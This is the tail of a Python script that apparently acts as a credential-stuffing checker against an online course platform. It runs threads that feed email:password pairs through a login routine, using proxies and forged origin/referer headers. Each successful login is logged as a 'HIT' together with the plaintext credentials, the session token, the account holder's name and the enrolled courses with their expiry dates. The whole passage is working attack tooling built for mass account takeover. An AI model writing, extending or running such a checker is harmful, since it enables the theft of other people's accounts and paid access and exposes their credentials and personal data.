                res = do_login(email, password, args.school_id, rtoken, device_id,
                               args.proxy, args.timeout, args.verify, origin, referer)
                if res["ok"]:
                    token = res["token"]
                    info = res["info"] or {}
                    if ids:
                        products = do_products(token, args.school_id, ids, args.proxy,
                                               args.timeout, args.verify, origin, referer)
                        courses = [p["title"] for p in products]
                        course_label = "products"
                        expiry_map = {}
                    else:
                        detailed = do_enrolled_courses_detailed(
                            token, args.school_id, args.proxy, args.timeout,
                            args.verify, origin, referer)
                        courses = [d["title"] for d in detailed]
                        expiry_map = {d["title"]: d.get("expiry") for d in detailed}
                        course_label = "enrolled"
                    name = info.get("name") or ""
                    with lock:
                        stats["hit"] += 1
                    line = "HIT | %s:%s" % (email, password)
                    if name:
                        line += " | name=%s" % name
                    line += "\n      token=%s" % token
                    if courses:
                        if expiry_map:
                            items = []
                            for t in courses:
                                exp = expiry_map.get(t)
                                items.append("%s [expires: %s]" % (t, exp or "N/A"))
                            line += "\n      %s(%d): %s" % (course_label, len(courses),
                                                            ", ".join(items))
                        else:
                            line += "\n      %s(%d): %s" % (course_label, len(courses),
                                                            ", ".join(courses))
                    else:
                        line += "\n      %s: none" % course_label
                    out(line)
                else:
                    with lock:
                        stats["bad"] += 1
                    if args.show_bad:
                        out("BAD | %s:%s | %s" % (email, password, res["reason"]))
            except Exception as e:
                with lock:
                    stats["bad"] += 1
                if args.show_bad:
                    out("ERR | %s:%s | %r" % (email, password, e))
            q.task_done()

    threads = []
    for _ in range(max(1, args.threads)):
        t = threading.Thread(target=worker, daemon=True)
        t.start()
        threads.append(t)

    q.join()
    for _ in threads:
        q.put(None)
    for t in threads:
        t.join()

    print("-" * 80)
    print("Done. HIT=%d  BAD=%d" % (stats["hit"], stats["bad"]))


if __name__ == "__main__":
    main()
